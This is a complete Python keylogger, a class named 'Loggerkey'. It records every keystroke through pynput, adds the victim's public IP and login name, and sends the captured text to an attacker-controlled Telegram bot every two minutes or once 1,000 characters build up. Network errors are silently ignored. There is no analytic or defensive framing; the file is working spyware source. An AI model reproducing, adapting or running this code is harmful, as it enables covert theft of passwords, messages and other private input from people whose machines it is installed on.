import os
import ctypes 
import random
import requests
import threading
from pynput.keyboard import Key, Listener, Controller, KeyCode

class Loggerkey:
    
    def __init__(self, apiKey, idChat, systemN):
        self.API_KEY = apiKey
        self.ID_CHAT = idChat
        self.systemN = systemN
        self.pc_user = os.getlogin() if self.systemN == "windows" else os.getuid()
        self.ip = self.get_public_ip()
        self.BuffInit= f"[{self.ip}:{self.pc_user}]:> "
        self.log = self.BuffInit
        self.is_first_run = True
        self.shutdown_request = False
        self.shift_pressed = False
        self.caps_lock_on = False
        self.keyboard = Controller()
        self.timer = None
        self.check_caps_lock()

    def start(self) -> None:
        with Listener(on_press=self.pressed_key, on_release=self.on_release) as k:
            self.report()
            k.join()

    def report(self) -> None:
        telegram_body = f"[+] The keylogger {self.ip} has started successfully!" if self.is_first_run else self.log
        if telegram_body and (self.is_first_run or len(self.log.strip()) > len(self.BuffInit)):
            try:
                url = f"https://api.telegram.org/bot{self.API_KEY}/sendMessage"
                requests.post(url, 
                        data={'chat_id': self.ID_CHAT, 'text': telegram_body},
                        timeout=random.randint(2, 6))
            except:
                pass
        self.log = self.BuffInit
        if self.is_first_run:
            self.is_first_run = False
        if not self.shutdown_request:
            self.timer = threading.Timer(120, self.report)
            self.timer.start()

    def pressed_key(self, key: Key | KeyCode) -> None:
        try:
            if key in [Key.shift, Key.shift_r]:
                self.shift_pressed = True
                return
            elif key == Key.caps_lock:
                self.caps_lock_on = not self.caps_lock_on
                return
            self.check_caps_lock()
            if hasattr(key, 'char') and key.char is not None:
                upper_case = self.shift_pressed != self.caps_lock_on
                char = key.char.upper() if upper_case else key.char.lower()
                self.log += char
            elif key == Key.space:
                self.log += " "
            elif key == Key.backspace:
                self.log = self.log[:-1] if self.log else ""
            self.check_log_length()
        except AttributeError:
            pass
    
    def check_caps_lock(self):
        try:
            if self.systemN == "windows":
                self.caps_lock_on = ctypes.windll.user32.GetKeyState(0x14) & 0xffff != 0
            elif self.systemN == "linux":
                from Xlib import display
                d = display.Display()
                k = d.get_keyboard_control()
                self.caps_lock_on = bool(k.led_mask & 1)
        except Exception as e:
            self.caps_lock_on = False

    def on_release(self, key: Key | KeyCode) -> None:
        if key in [Key.shift, Key.shift_r]:
            self.shift_pressed = False

    def check_log_length(self): 
        if len(self.log) > 1000:
            self.report()

    def get_public_ip(self) -> str:
        try:
            response = requests.get('https://ifconfig.io/ip')
            return response.text.strip()
        except requests.RequestException as e:
            return None
